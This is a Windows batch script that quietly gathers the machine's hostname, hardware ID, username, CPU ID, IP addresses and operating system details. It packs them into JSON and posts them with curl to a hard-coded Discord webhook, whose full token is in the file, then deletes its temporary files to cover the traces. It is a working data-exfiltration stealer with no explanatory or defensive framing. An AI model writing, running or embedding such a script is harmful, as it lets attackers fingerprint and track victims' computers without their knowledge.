@echo off 
hostname>pcname.txt 
wmic csproduct get uuid /format:value | findstr UUID > hwid.txt  
echo %username%>pcusername.txt 
wmic cpu get processorid /format:value | findstr ProcessorId > cpuid.txt 
ipconfig | findstr /I "ipv4 address" > ipaddr.txt
wmic os get osarchitecture /format:value | findstr OSArchitecture > osarch.txt
wmic os get caption /format:value | findstr Caption > osname.txt

setlocal enabledelayedexpansion
set "pcname="
set "hwid="
set "username="
set "cpuid="
set "ipaddr="
set "osarch="
set "osname="

for /f "tokens=1* delims==" %%a in (hwid.txt) do set "hwid=%%b"
for /f "tokens=1* delims==" %%a in (cpuid.txt) do set "cpuid=%%b"
for /f "tokens=1* delims==" %%a in (osarch.txt) do set "osarch=%%b"
for /f "tokens=1* delims==" %%a in (osname.txt) do set "osname=%%b"
for /f "delims=" %%a in (pcname.txt) do set "pcname=%%a"
for /f "delims=" %%a in (pcusername.txt) do set "username=%%a"
for /f "tokens=* delims= " %%a in (ipaddr.txt) do if not "%%a"=="" (set "ipaddr=!ipaddr! %%a")

(
echo {
echo   "content": "**System Information**\nHostname: !pcname!\nHWID: !hwid!\nUsername: !username!\nCPU ID: !cpuid!\nIP Address: !ipaddr!\nOS Architecture: !osarch!\nOS: !osname!"
echo }
) > payload.json

curl -X POST -H "Content-Type: application/json" -d @payload.json https://discord.com/api/webhooks/1459264288815321099/xpKw6LubG5rM7w3S5tbIkPJHBuSWzS3p1MOYp4oIvMtM88xCymwpa55fYjqm6FJsNgrI

del pcname.txt 
del hwid.txt 
del pcusername.txt 
del cpuid.txt 
del ipaddr.txt 
del osarch.txt 
del osname.txt 
del payload.json 
